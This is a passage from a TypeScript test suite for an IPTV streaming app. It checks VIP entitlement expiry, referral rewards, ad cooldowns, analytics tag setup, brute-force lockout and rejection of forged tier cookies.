      querySelectorAll: () => [],
      addEventListener: () => {},
    },
  };
  sb.window = sb;
  vm.runInNewContext(adGateSource, sb, { filename: 'ad-gate.js' });
  vm.runInNewContext(rewardAdsSource, sb, { filename: 'rewardAds.js' });

  assert.equal(store.has('mrs_vip_ads_hint'), false);
  assert.equal(sb.MRS_REWARD_ADS.getCooldownRemainingMinutes(), 2);
});

test('51. Centralized getRemainingTimestampSeconds consistency across internal API, referral sync, revoke validation, and standalone mrsVip.js', async () => {
  const { getRemainingTimestampSeconds } = await import('../src/lib/timestampHelper.js');
  const { createInternalRouter } = await import('../server/mrs-iptv-backend/src/internal.js');
  const { createApiKey } = await import('../server/mrs-iptv-backend/src/apiKeys.js');

  // 1. Internal API /entitlement & /verify daysLeft match Math.ceil(getRemainingTimestampSeconds / 86400)
  const testUserId = 'usr_test_51';
  const testEmail = 'test51@example.com';
  const endsAt = new Date(Date.now() + 5 * 86400_000 + 3600_000).toISOString();
  run("DELETE FROM entitlements WHERE user_id = ?", testUserId);
  run("DELETE FROM users WHERE id = ? OR email = ?", testUserId, testEmail);
  run(
    "INSERT INTO users(id, email, role, status, created_at) VALUES (?, ?, 'customer', 'active', ?)",
    testUserId, testEmail, nowIso()
  );
  run(
    `INSERT INTO entitlements(user_id, plan, active, device_limit, starts_at, ends_at, created_at)
     VALUES (?, '1m', 1, 2, ?, ?, ?)`,
    testUserId, nowIso(), endsAt, nowIso()
  );

  const readKey = createApiKey('test-51-reader', ['entitlement:read']);
  const internalApp = express();
  internalApp.use(express.json());
  internalApp.use('/api/internal', createInternalRouter(() => true));
  const internalServer = await new Promise<http.Server>((resolve) => {
    const srv = internalApp.listen(0, '127.0.0.1', () => resolve(srv));
  });

  try {
    const port = (internalServer.address() as any).port;
    const internalBase = `http://127.0.0.1:${port}`;
    const expectedDays = Math.ceil(getRemainingTimestampSeconds(endsAt) / 86400);

    const entRes = await fetch(`${internalBase}/api/internal/entitlement?email=${encodeURIComponent(testEmail)}`, {
      headers: { Authorization: `Bearer ${readKey.plaintextKey}` },
    });
    assert.equal(entRes.status, 200);
    const entJson = (await entRes.json()) as any;
    assert.equal(entJson.entitled, true);
    assert.equal(entJson.entitlement.daysLeft, expectedDays);

    const verRes = await fetch(
      `${internalBase}/api/internal/verify?email=${encodeURIComponent(testEmail)}&target=${encodeURIComponent('https://stream.example.com/live.m3u8')}`,
      { headers: { Authorization: `Bearer ${readKey.plaintextKey}` } }
    );
    assert.equal(verRes.status, 200);
    const verJson = (await verRes.json()) as any;
    assert.equal(verJson.entitled, true);
    assert.equal(verJson.entitlement.daysLeft, expectedDays);
  } finally {
    await new Promise<void>((resolve) => internalServer.close(() => resolve()));
  }

  // 2. referral.ts syncReferralVipReward validates expiry via getRemainingTimestampSeconds & parseTimestampMs
  const { syncReferralVipReward } = await import('../src/lib/referral.js');
  const origWin = (globalThis as any).window;
  const origLs = (globalThis as any).localStorage;
  const origSs = (globalThis as any).sessionStorage;
  const origDoc = (globalThis as any).document;
  const origFetch = globalThis.fetch;

  const refStore = new Map<string, string>([['mrs_device_id', 'ref-dev-51-0001']]);
  try {
    (globalThis as any).localStorage = {
      getItem: (k: string) => (refStore.has(k) ? refStore.get(k)! : null),
      setItem: (k: string, v: string) => refStore.set(String(k), String(v)),
      removeItem: (k: string) => refStore.delete(String(k)),
    };
    (globalThis as any).sessionStorage = {
      getItem: () => 'sess_ref_51',
      setItem: () => {},
    };
    (globalThis as any).document = { cookie: '' };
    (globalThis as any).window = {};

    const pastIso = new Date(Date.now() - 60_000).toISOString();
    const soonIso = new Date(Date.now() + 2 * 3600_000).toISOString();
    const laterIso = new Date(Date.now() + 24 * 3600_000).toISOString();

    // Expired reward ignored
    globalThis.fetch = (async () => ({
      ok: true,
      json: async () => ({ hasActiveReward: true, reward: { rewardType: '1_MONTH_VIP', expiryDate: pastIso } }),
    })) as any;
    assert.equal(await syncReferralVipReward(), null);
    assert.equal(refStore.has('shahintv_adfree_activation'), false);

    // Valid future reward applied
    globalThis.fetch = (async () => ({
      ok: true,
      json: async () => ({ hasActiveReward: true, reward: { rewardType: '1_MONTH_VIP', expiryDate: laterIso } }),
    })) as any;
    const synced = await syncReferralVipReward();
    assert.ok(synced && synced.isActive);
    assert.equal(synced?.expiryDate, laterIso);

    // Shorter reward does NOT downgrade existing longer local pass
    globalThis.fetch = (async () => ({
      ok: true,
      json: async () => ({ hasActiveReward: true, reward: { rewardType: '1_WEEK_VIP', expiryDate: soonIso } }),
    })) as any;
    assert.equal(await syncReferralVipReward(), null);
    assert.equal(JSON.parse(refStore.get('shahintv_adfree_activation')!).expiryDate, laterIso);
  } finally {
    (globalThis as any).window = origWin;
    (globalThis as any).localStorage = origLs;
    (globalThis as any).sessionStorage = origSs;
    (globalThis as any).document = origDoc;
    globalThis.fetch = origFetch;
  }

  // 3. /api/admin/rewards/revoke expiresAt validation rejects past/invalid timestamps and accepts future timestamps
  const revHash = 'ab'.repeat(16);
  for (const badExp of ['not-a-timestamp', new Date(Date.now() - 10_000).toISOString()]) {
    const badRes = await fetch(`${baseUrl}/api/admin/rewards/revoke`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
      body: JSON.stringify({ deviceHash: revHash, expiresAt: badExp }),
    });
    assert.equal(badRes.status, 400);
    assert.equal(((await badRes.json()) as any).error.code, 'invalid_expires_at');
  }
  const okRevRes = await fetch(`${baseUrl}/api/admin/rewards/revoke`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({ deviceHash: revHash, expiresAt: new Date(Date.now() + 3600_000).toISOString() }),
  });
  assert.equal(okRevRes.status, 200);
  await fetch(`${baseUrl}/api/admin/rewards/unrevoke`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'x-admin-token': 'test-admin-secret-123' },
    body: JSON.stringify({ deviceHash: revHash }),
  });

  // 4. Standalone server/mrs-iptv-backend/frontend/mrsVip.js getCachedEntitlement
  const sdkStore = new Map<string, string>();
  const origSdkLs = (globalThis as any).localStorage;
  const origSdkWin = (globalThis as any).window;
  try {
    (globalThis as any).localStorage = {
      getItem: (k: string) => (sdkStore.has(k) ? sdkStore.get(k)! : null),
      setItem: (k: string, v: string) => sdkStore.set(String(k), String(v)),
      removeItem: (k: string) => sdkStore.delete(String(k)),
    };
    const sdkMod = await import(`../server/mrs-iptv-backend/frontend/mrsVip.js?v=${Date.now()}`);
    sdkStore.set('mrs_vip_entitlement', JSON.stringify({
      plan: '1m',
      expiresAt: new Date(Date.now() + 120_000).toISOString(),
      token: 'tok-sdk-51',
    }));
    assert.equal(sdkMod.isVip(), true);
    (globalThis as any).window = { MRS_ENTITLEMENT: { getRemainingTimestampSeconds: () => 0 } };
    assert.equal(sdkMod.isVip(), false);
  } finally {
    (globalThis as any).localStorage = origSdkLs;
    (globalThis as any).window = origSdkWin;
  }
});

test('52. Google Tag placement in index.html and consistent ad cooldowns/thresholds via getRemainingTimestampSeconds & isTimestampExpired', async () => {
  // 1. Google tag placed once, immediately after <head>
  const indexHtml = fs.readFileSync(path.join(process.cwd(), 'index.html'), 'utf8');
  const tagMatches = indexHtml.match(/googletagmanager\.com\/gtm\.js\?id=GTM-WMDR725B/g) || [];
  assert.equal(tagMatches.length, 1, 'Expected exactly one Google tag in index.html');
  assert.match(
    indexHtml,
    /<head>\s*<!-- Google tag \(gtag\.js\) -->\s*<script async src="https:\/\/www\.googletagmanager\.com\/gtm\.js\?id=GTM-WMDR725B"><\/script>/
  );

  // 2. adSystem.ts canTriggerInterstitialAd & hasUserViewedAdInLastHour use unified expiration checks
  const adSysMod = await import('../src/lib/adSystem.js');
  const origWin = (globalThis as any).window;
  const origDoc = (globalThis as any).document;
  const origLs = (globalThis as any).localStorage;
  const store = new Map<string, string>();

  try {
    (globalThis as any).localStorage = {
      getItem: (k: string) => (store.has(k) ? store.get(k)! : null),
      setItem: (k: string, v: string) => store.set(String(k), String(v)),
      removeItem: (k: string) => store.delete(String(k)),
    };
    (globalThis as any).document = {
      cookie: '',
      documentElement: { getAttribute: () => 'free' },
    };
    (globalThis as any).window = {
      MRS_AD_STATE: 'free',
      MRS_ADS: { state: () => 'free', isVip: () => false },
    };

    const now = Date.now();
    store.set('mrs_last_interstitial_shown_at', String(now - 30_000));
    assert.equal(adSysMod.canTriggerInterstitialAd(180_000), false);
    store.set('mrs_last_interstitial_shown_at', String(now - 200_000));
    assert.equal(adSysMod.canTriggerInterstitialAd(180_000), true);

    store.set('mrs_last_ad_click_at', String(now - 10 * 60_000));
    assert.equal(adSysMod.hasUserViewedAdInLastHour(), true);
    store.set('mrs_last_ad_click_at', String(now - 61 * 60_000));
    assert.equal(adSysMod.hasUserViewedAdInLastHour(), false);
  } finally {
    (globalThis as any).window = origWin;
    (globalThis as any).document = origDoc;
    (globalThis as any).localStorage = origLs;
  }

  // 3. security.ts brute-force lock enforces remaining seconds via getRemainingTimestampSeconds & isTimestampExpired
  const { checkBruteForceLock, recordFailedCodeAttempt, clearFailedCodeAttempts } = await import('../server/security.js');
  const fakeReq: any = {
    ip: '198.51.100.52',
    path: '/api/activate',
    headers: {},
    body: { deviceId: 'bf-test-dev-52' },
    query: {},
    get: () => '',
  };
  clearFailedCodeAttempts(fakeReq);
  for (let i = 0; i < 5; i++) {
    recordFailedCodeAttempt(fakeReq);
  }
  const lockStatus = checkBruteForceLock(fakeReq);
  assert.equal(lockStatus.locked, true);
  assert.ok(lockStatus.remainingSec >= 890 && lockStatus.remainingSec <= 900);
  clearFailedCodeAttempts(fakeReq);
  assert.equal(checkBruteForceLock(fakeReq).locked, false);
});

test('53. GA4 G-L1NB0LV3VX setup, event-triggered VIP reward prompt rules, desktop-only player-below banner, and multi-month VIP expiry upsell', async () => {
  // 1. index.html configures GA4 G-L1NB0LV3VX inside the single head tag
  const indexHtml = fs.readFileSync(path.join(process.cwd(), 'index.html'), 'utf8');
  assert.ok(indexHtml.includes("gtag('config', 'G-L1NB0LV3VX');"), 'index.html should configure G-L1NB0LV3VX');
  const gtmMatches = indexHtml.match(/googletagmanager\.com\/gtm\.js\?id=GTM-WMDR725B/g) || [];
  assert.equal(gtmMatches.length, 1, 'Expected single Google tag in index.html');

  // 2. analytics.ts safe GA4 helper behavior
  const { GA_MEASUREMENT_ID, trackGaEvent, trackGaPageView } = await import('../src/lib/analytics.js');
  assert.equal(GA_MEASUREMENT_ID, 'G-L1NB0LV3VX');

  const origWin = (globalThis as any).window;
  try {
    (globalThis as any).window = {};
    // Should not throw when gtag is unavailable
    assert.doesNotThrow(() => trackGaEvent('test_noop'));
    assert.doesNotThrow(() => trackGaPageView('/home', 'Home'));

    const gaCalls: any[][] = [];
    (globalThis as any).window = {
      gtag: (...args: any[]) => {
        gaCalls.push(args);
      },
    };
    trackGaEvent('vip_channel_locked_tap', { channel_id: 'ch_vip_1' });
    trackGaPageView('/live', 'Live Directory');
    assert.deepEqual(gaCalls[0], [
      'event',
      'vip_channel_locked_tap',
      { channel_id: 'ch_vip_1' },
    ]);
    assert.deepEqual(gaCalls[1], [
      'config',
      'G-L1NB0LV3VX',
      { page_path: '/live', page_title: 'Live Directory' },
    ]);
  } finally {
    (globalThis as any).window = origWin;
  }

  // 3. channelVip.ts event-triggered rewarded prompt gating (never on initial_load)
  const { isVipChannel, isMajorMatchChannel, canPromptRewardedVipOnEvent } = await import('../src/lib/channelVip.js');
  const vipCh = { id: 'v1', name: 'Star Sports VIP', category: 'Sports', vipOnly: true };
  const matchCh = {
    id: 'm1',
    name: 'T Sports HD',
    category: 'Sports',
    matchSnippet: { teams: 'BAN vs IND', score: '210/4', eventStage: 'Live' },
  };
  const newsCh = { id: 'n1', name: 'Channel 24 News', category: 'News' };

  assert.equal(isVipChannel(vipCh), true);
  assert.equal(isVipChannel(newsCh), false);
  assert.equal(isMajorMatchChannel(matchCh), true);
  assert.equal(isMajorMatchChannel(newsCh), false);

  assert.equal(
    canPromptRewardedVipOnEvent({
      reason: 'initial_load',
      isFreeMode: true,
      isVipActive: false,
      rewardAvailable: true,
      channel: matchCh,
      watchedMs: 120_000,
    }),
    false
  );
  assert.equal(
    canPromptRewardedVipOnEvent({
      reason: 'vip_channel',
      isFreeMode: true,
      isVipActive: false,
      rewardAvailable: true,
      channel: vipCh,
    }),
    true
  );
  assert.equal(
    canPromptRewardedVipOnEvent({
      reason: 'major_match_finished',
      isFreeMode: true,
      isVipActive: false,
      rewardAvailable: true,
      channel: matchCh,
      watchedMs: 5_000,
    }),
    false
  );
  assert.equal(
    canPromptRewardedVipOnEvent({
      reason: 'major_match_finished',
      isFreeMode: true,
      isVipActive: false,
      rewardAvailable: true,
      channel: matchCh,
      watchedMs: 30_000,
    }),
    true
  );
  assert.equal(
    canPromptRewardedVipOnEvent({
      reason: 'major_match_finished',
      isFreeMode: true,
      isVipActive: true,
      rewardAvailable: true,
      channel: matchCh,
      watchedMs: 30_000,
    }),
    false
  );

  // 4. Verify desktop-only static player-below unit, zero unprompted App.tsx ad timers, and multi-month savings in expiry notices & PremiumModal
  const appSrc = fs.readFileSync(path.join(process.cwd(), 'src/App.tsx'), 'utf8');
  const adBannerSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/AdBannerUnit.tsx'), 'utf8');
  const playerSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/VideoPlayer.tsx'), 'utf8');
  const premiumSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/PremiumModal.tsx'), 'utf8');

  assert.equal(appSrc.includes('ModernAdModal'), false, 'Unprompted 5-min ModernAdModal should be removed');
  assert.equal(appSrc.includes('HourlyAdReminderOverlay'), false, 'Unprompted HourlyAdReminderOverlay should be removed');
  assert.ok(appSrc.includes('RewardVipPromptModal'));
  assert.ok(appSrc.includes('Save 10 TK on 2M · Save 50 TK on 6M · Save 100 TK on 12M VIP Passes.'));
  assert.ok(/openVipModal\(6(?:,\s*'reward_expired'(?:,\s*'reward_expired')?)?\)/.test(appSrc));

  assert.ok(adBannerSrc.includes("placement === 'player-below'"));
  assert.ok(adBannerSrc.includes('isDesktopViewport'));
  assert.ok(adBannerSrc.includes('hidden lg:flex'));
  assert.ok(playerSrc.includes('placement="player-below"'));
  assert.ok(playerSrc.includes('hidden lg:flex justify-center'));

  assert.ok(premiumSrc.includes('initialMonths'));
  assert.ok(premiumSrc.includes('Save 100 TK · Best Value'));

  // 5. Centralized timestamp parsing across both mrsVip utilities & shared DNS cache timestamp checks
  const mrsVipTsSrc = fs.readFileSync(path.join(process.cwd(), 'src/lib/mrsVip.ts'), 'utf8');
  const mrsVipJsSrc = fs.readFileSync(path.join(process.cwd(), 'server/mrs-iptv-backend/frontend/mrsVip.js'), 'utf8');
  const checkerSrc = fs.readFileSync(path.join(process.cwd(), 'server/livecheck/checker.ts'), 'utf8');
  const pipelineSrc = fs.readFileSync(path.join(process.cwd(), 'server/livecheck/pipeline.ts'), 'utf8');
  const securitySrc = fs.readFileSync(path.join(process.cwd(), 'server/security.ts'), 'utf8');
  const dailyModalSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/DailyAdGateModal.tsx'), 'utf8');
  const watchBtnSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/WatchAdVipButton.tsx'), 'utf8');

  assert.equal(mrsVipJsSrc.includes('Date.parse('), false, 'mrsVip.js should delegate to shared timestampHelper.js');
  assert.ok(mrsVipJsSrc.includes("timestampHelper.js'"), 'mrsVip.js should import shared timestampHelper.js');
  assert.ok(mrsVipTsSrc.includes('parseTimestampMs'), 'mrsVip.ts should use centralized parseTimestampMs');
  assert.ok(mrsVipTsSrc.includes('isTimestampExpired'), 'mrsVip.ts should use centralized isTimestampExpired');

  assert.ok(checkerSrc.includes('getFreshDnsCacheIps'));
  assert.ok(checkerSrc.includes('isTimestampExpired(cached.expiresAt'));
  assert.ok(pipelineSrc.includes('isTimestampExpired(stat.mtimeMs + ttl)'));
  assert.ok(securitySrc.includes('isTimestampExpired(cached.expiresAt, now)'));

  assert.ok(dailyModalSrc.includes("trackGaEvent('daily_ad_completed'"));
  assert.ok(watchBtnSrc.includes("trackGaEvent('reward_vip_unlocked'"));
  assert.ok(premiumSrc.includes("trackGaEvent('vip_order_submitted'"));
  assert.ok(premiumSrc.includes("trackGaEvent('vip_code_activated'"));
});

test('54. Standardized isTimestampExpired usage, centralized CSP_CONNECT_HOSTS, and deduplicated GA4 vip_order_completed tracking', async () => {
  // 1. trackVipOrderCompleted deduplicates per orderId via Set + sessionStorage and fires for distinct IDs
  const { trackVipOrderCompleted } = await import('../src/lib/analytics.js');
  const origWin = (globalThis as any).window;
  const origSession = (globalThis as any).sessionStorage;
  const sessionStore = new Map<string, string>();
  const gaCalls: any[][] = [];

  try {
    (globalThis as any).window = {
      gtag: (...args: any[]) => {
        gaCalls.push(args);
      },
    };
    (globalThis as any).sessionStorage = {
      getItem: (k: string) => (sessionStore.has(k) ? sessionStore.get(k)! : null),
      setItem: (k: string, v: string) => {
        sessionStore.set(k, String(v));
      },
      removeItem: (k: string) => {
        sessionStore.delete(k);
      },
    };

    const orderA = `ord_test_${Date.now()}_a`;
    const orderB = `ord_test_${Date.now()}_b`;

    const firstA = trackVipOrderCompleted({
      orderId: orderA,
      plan: '6m',
      months: 6,
      channel: 'bkash',
      currency: 'BDT',
      verificationMethod: 'instant',
      autoActivated: true,
      source: 'premium_modal_submit',
    });
    const dupA = trackVipOrderCompleted({
      orderId: orderA,
      plan: '6m',
      months: 6,
      channel: 'bkash',
      currency: 'BDT',
      verificationMethod: 'polling',
      autoActivated: true,
      source: 'boot_sync',
    });
    const firstB = trackVipOrderCompleted({
      orderId: orderB,
      plan: '12m',
      months: 12,
      channel: 'binance',
      currency: 'USD',
      verificationMethod: 'instant',
      autoActivated: false,
      source: 'android_tv_gate_submit',
    });

    assert.equal(firstA, true);
    assert.equal(dupA, false);
    assert.equal(firstB, true);
    assert.equal(gaCalls.length, 2);
    assert.deepEqual(gaCalls[0], [
      'event',
      'vip_order_completed',
      {
        transaction_id: orderA,
        plan: '6m',
        months: 6,
        channel: 'bkash',
        currency: 'BDT',
        verification_method: 'instant',
        auto_activated: true,
        source: 'premium_modal_submit',
      },
    ]);
    assert.deepEqual(gaCalls[1], [
      'event',
      'vip_order_completed',
      {
        transaction_id: orderB,
        plan: '12m',
        months: 12,
        channel: 'binance',
        currency: 'USD',
        verification_method: 'instant',
        auto_activated: false,
        source: 'android_tv_gate_submit',
      },
    ]);
    assert.equal(sessionStore.get(`mrs_ga_vip_order_completed_${orderA}`), '1');
  } finally {
    (globalThis as any).window = origWin;
    (globalThis as any).sessionStorage = origSession;
  }

  // 2. PremiumModal, AndroidTvVipGate, and App boot sync wire vip_order_completed tracking
  const premiumSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/PremiumModal.tsx'), 'utf8');
  const tvGateSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/AndroidTvVipGate.tsx'), 'utf8');
  const appSrc = fs.readFileSync(path.join(process.cwd(), 'src/App.tsx'), 'utf8');
  assert.ok(premiumSrc.includes('trackVipOrderCompleted('));
  assert.ok(tvGateSrc.includes('trackVipOrderCompleted('));
  assert.ok(tvGateSrc.includes("trackGaEvent('vip_code_activated'"));
  assert.ok(appSrc.includes('trackVipOrderCompleted('));
  assert.ok(appSrc.includes('resolvedClaimSource') || appSrc.includes("source: 'boot_auto_claim'"));

  // 3. Backend & frontend mrsVip.js exported isTimestampExpired & getCachedEntitlement behavior
  const origLocalStorage = (globalThis as any).localStorage;
  const lsMap = new Map<string, string>();
  try {
    (globalThis as any).localStorage = {
      getItem: (k: string) => (lsMap.has(k) ? lsMap.get(k)! : null),
      setItem: (k: string, v: string) => lsMap.set(k, String(v)),
      removeItem: (k: string) => lsMap.delete(k),
    };
    const mrsVipJs = await import('../server/mrs-iptv-backend/frontend/mrsVip.js');
    const nowMs = Date.now();
    assert.equal(mrsVipJs.isTimestampExpired(nowMs - 1000, nowMs), true);
    assert.equal(mrsVipJs.isTimestampExpired(nowMs + 60_000, nowMs), false);

    lsMap.set(
      'mrs_vip_entitlement',
      JSON.stringify({
        plan: '1m',
        planLabel: '1 Month',
        expiresAt: new Date(nowMs - 5000).toISOString(),
        token: 'expired-tok',
      })
    );
    assert.equal(mrsVipJs.getCachedEntitlement(), null);

    const futureIso = new Date(nowMs + 120_000).toISOString();
    lsMap.set(
      'mrs_vip_entitlement',
      JSON.stringify({
        plan: '1m',
        planLabel: '1 Month',
        expiresAt: futureIso,
        token: 'active-tok',
      })
    );
    const cached = mrsVipJs.getCachedEntitlement();
    assert.ok(cached && cached.active === true && cached.token === 'active-tok');
  } finally {
    (globalThis as any).localStorage = origLocalStorage;
  }

  // 4. Standardized isTimestampExpired across server and client modules + centralized CSP_CONNECT_HOSTS
  const filesUsingTimestampExpired = [
    'server/security.ts',
    'server/adsRouter.ts',
    'server/m3uChecker.ts',
    'server/ai.ts',
    'server/livecheck/pipeline.ts',
    'server/mrs-iptv-backend/src/checkoutShield.js',
    'server/mrs-iptv-backend/src/internal.js',
    'server/mrs-iptv-backend/src/redeem.js',
    'server/mrs-iptv-backend/src/db.js',
    'src/lib/mrsVip.ts',
    'server/mrs-iptv-backend/frontend/mrsVip.js',
  ];
  for (const relPath of filesUsingTimestampExpired) {
    const src = fs.readFileSync(path.join(process.cwd(), relPath), 'utf8');
    assert.ok(src.includes('isTimestampExpired('), `${relPath} should use centralized isTimestampExpired`);
  }

  const securitySrc = fs.readFileSync(path.join(process.cwd(), 'server/security.ts'), 'utf8');
  assert.ok(securitySrc.includes('export const CSP_CONNECT_HOSTS = ['));
  assert.ok(securitySrc.includes('...CSP_CONNECT_HOSTS,'));
});

test('55. Manual timestamp comparisons in server.ts, adsRouter.ts, redeem.js, and verify.js standardized with isTimestampExpired', async () => {
  const serverSrc = fs.readFileSync(path.join(process.cwd(), 'server.ts'), 'utf8');
  const adsRouterSrc = fs.readFileSync(path.join(process.cwd(), 'server/adsRouter.ts'), 'utf8');
  const verifySrc = fs.readFileSync(path.join(process.cwd(), 'server/mrs-iptv-backend/src/verify.js'), 'utf8');
  const redeemSrc = fs.readFileSync(path.join(process.cwd(), 'server/mrs-iptv-backend/src/redeem.js'), 'utf8');

  assert.equal(serverSrc.includes('Date.parse('), false, 'server.ts should not call raw Date.parse(');
  assert.ok(serverSrc.includes("from \"./src/lib/timestampHelper.js\""), 'server.ts should import shared timestampHelper');
  assert.ok(serverSrc.includes('isTimestampExpired(val.expiresAt, now)'));
  assert.ok(serverSrc.includes('isTimestampExpired(record.expiryDate, nowMs)'));
  assert.ok(serverSrc.includes('!isTimestampExpired(cached.expiresAt)'));
  assert.ok(serverSrc.includes('getRemainingTimestampSeconds(sqlResult.expiresAt)'));

  assert.ok(adsRouterSrc.includes('!isTimestampExpired(createdMs + requiredWatchMs, nowMs)'));
  assert.ok(adsRouterSrc.includes('!isTimestampExpired(createdMs + minWatchMs, nowMs)'));
  assert.ok(adsRouterSrc.includes('isTimestampExpired(parsedMs)'));

  assert.ok(verifySrc.includes("import { isTimestampExpired, parseTimestampMs } from '../../../src/lib/timestampHelper.js'"));
  assert.ok(verifySrc.includes('isTimestampExpired(receivedMs + hours(config.paymentMaxAgeHours), createdMs)'));

  assert.ok(redeemSrc.includes('isTimestampExpired(revokedMs, liftedMs)'));

  const { isTimestampExpired } = await import('../src/lib/timestampHelper.js');
  const base = 1_780_000_000_000;
  assert.equal(isTimestampExpired(base, base), true);
  assert.equal(isTimestampExpired(base + 1, base), false);
  assert.equal(isTimestampExpired(base - 1, base), true);
  assert.equal(isTimestampExpired('not-a-timestamp', base), false);
});

test('56. Complete Live Run Mode audit, 4-tier channel URL gating, MRS_ADS.tier/showGate/showReward APIs, and Daily Gate UX rules', async () => {
  // 1. Zero testMode=true, zero placeholder banners, zero test preview UI anywhere in production files
  const liveFiles = [
    'public/ads.config.js',
    'public/ad-gate.js',
    'public/ad-manager.js',
    'public/rewardAds.js',
    'src/lib/useAdGate.ts',
    'src/components/DailyAdGateModal.tsx',
    'src/components/AdBannerUnit.tsx',
    'src/components/AdminDashboardView.tsx',
    'src/components/RewardedAdInterstitial.tsx',
    'src/components/ModernAdModal.tsx',
    'src/components/HourlyAdReminderOverlay.tsx',
    'server/adsRouter.ts',
    'server/mrs-iptv-backend/src/config.js',
    '.env.example',
    'render.yaml',
    'README.md',
  ];
  for (const rel of liveFiles) {
    const content = fs.readFileSync(path.join(process.cwd(), rel), 'utf8');
    assert.equal(/\[TEST 320x50\]|\[TEST 728x90\]|Preview Test Mode|Test Mode Preview|ADS_TEST_MODE=true/i.test(content), false, `Test-mode string found in ${rel}`);
  }

  // 2. Verify ad-gate.js exposes tier(), showGate(), showReward(), and sets data-mrs-tier attribute
  const gateStore = new Map<string, string>();
  const domAttrs = new Map<string, string>();
  const dispatched: Array<{ type: string; detail: any }> = [];
  const makeGateSandbox = (opts: { fetchData?: any; token?: string; dailyPass?: any } = {}) => {
    gateStore.clear();
    domAttrs.clear();
    if (opts.token) {
      gateStore.set('mrs_vip_entitlement', JSON.stringify({ token: opts.token, expiresAt: new Date(Date.now() + 3600_000).toISOString() }));
    }
    if (opts.dailyPass) {
      gateStore.set('mrs_daily_pass', JSON.stringify(opts.dailyPass));
    }
    const sb: any = {
      console, Date, Math, JSON, Promise, AbortController, encodeURIComponent, URL,
      setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
      CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
      addEventListener: () => {},
      dispatchEvent: (ev: any) => { dispatched.push({ type: ev.type, detail: ev.detail }); return true; },
      document: {
        cookie: '',
        head: { appendChild: (el: any) => el },
        documentElement: {
          setAttribute: (k: string, v: string) => domAttrs.set(k, String(v)),
          getAttribute: (k: string) => domAttrs.get(k) || null,
          appendChild: (el: any) => el,
        },
        getElementById: () => null,
        createElement: () => ({ style: {}, setAttribute: () => {}, appendChild: () => {} }),
        createTextNode: (t: string) => ({ textContent: t }),
        querySelectorAll: () => [],
      },
      navigator: { serviceWorker: { getRegistrations: async () => [] } },
      localStorage: {
        get length() { return gateStore.size; },
        key: (i: number) => Array.from(gateStore.keys())[i] ?? null,
        getItem: (k: string) => (gateStore.has(k) ? gateStore.get(k)! : null),
        setItem: (k: string, v: string) => gateStore.set(k, String(v)),
        removeItem: (k: string) => gateStore.delete(k),
      },
      fetch: async () => ({
        ok: true,
        status: 200,
        json: async () => ({ ok: true, data: opts.fetchData || { active: false } }),
      }),
    };
    sb.window = sb;
    vm.runInNewContext(adGateSource, sb, { filename: 'ad-gate.js' });
    return sb;
  };

  // No token & no daily pass -> 'none'
  const sbNone = makeGateSandbox();
  assert.equal(sbNone.MRS_ADS.tier(), 'none');
  assert.equal(typeof sbNone.MRS_ADS.showGate, 'function');
  assert.equal(typeof sbNone.MRS_ADS.showReward, 'function');

  // No token + valid daily pass -> 'daily'
  const sbDaily = makeGateSandbox({
    dailyPass: { tier: 'daily', passToken: 'daily-tok-test', adsDone: 1, adsRequired: 1, expiresAt: new Date(Date.now() + 3600_000).toISOString() },
  });
  assert.equal(sbDaily.MRS_ADS.tier(), 'daily');

  // Active paid VIP token -> 'vip'
  const sbVip = makeGateSandbox({
    token: 'vip-tok-56',
    fetchData: { active: true, plan: 'vip', tier: 'vip', expiresAt: new Date(Date.now() + 86400_000).toISOString() },
  });
  await sbVip.MRS_ADS.refresh();
  assert.equal(sbVip.MRS_ADS.tier(), 'vip');

  // Active 1h reward token -> 'reward'
  const sbReward = makeGateSandbox({
    token: 'rew-tok-56',
    fetchData: { active: true, plan: 'reward1h', tier: 'reward', expiresAt: new Date(Date.now() + 3600_000).toISOString() },
  });
  await sbReward.MRS_ADS.refresh();
  assert.equal(sbReward.MRS_ADS.tier(), 'reward');

  // 3. Server-side resolveRequestTierFromRequest enforces 4 tiers & strips URLs properly in server.ts
  const { resolveRequestTierFromRequest } = await import('../server/adsRouter.js');
  const { issueDailyPassToken, hashDevice, signToken } = await import('../server/mrs-iptv-backend/src/redeem.js');

  const makeMockReq = (headers: Record<string, string>) => {
    const normalized: Record<string, string> = {};
    for (const [k, v] of Object.entries(headers)) normalized[k.toLowerCase()] = v;
    return {
      headers: normalized,
      query: {},
      get: (name: string) => normalized[name.toLowerCase()],
    } as any;
  };

  const testDev = 'channel-gate-dev-56';
  const testDevHash = hashDevice(testDev);
  const noneTier = resolveRequestTierFromRequest(makeMockReq({ cookie: 'mrs_vip_active=1', 'x-device-id': testDev }));
  assert.equal(noneTier.tier, 'none', 'Forged mrs_vip_active=1 cookie must never grant VIP or daily tier');

  const futureExpMs = Date.now() + 3600_000;
  run(
    `INSERT OR REPLACE INTO daily_passes(device_hash, ip_hash, day, ads_done, started_at, pass_expires_at, fail_grants_used, updated_at)
     VALUES (?, 'ip56', '2026-12-06', 1, ?, ?, 0, ?)`,
    testDevHash,
    Date.now(),
    futureExpMs,
    Date.now()
  );
  const validDailyTok = issueDailyPassToken({
    deviceId: testDev,
    day: '2026-12-06',
    adsDone: 1,
    adsRequired: 1,
    expiresAtMs: futureExpMs,
  });
  const dailyTier = resolveRequestTierFromRequest(makeMockReq({ 'x-daily-token': validDailyTok, 'x-device-id': testDev }));
  assert.equal(dailyTier.tier, 'daily');

  const rewIns = run(
    `INSERT INTO reward_grants(device_hash, ip_hash, network, granted_at, expires_at) VALUES (?, 'ip56', 'monetag', ?, ?)`,
    testDevHash,
    new Date().toISOString(),
    new Date(futureExpMs).toISOString()
  );
  const validRewTok = signToken({
    v: 3,
    kind: 'reward',
    gid: Number(rewIns.lastInsertRowid),
    dev: testDevHash,
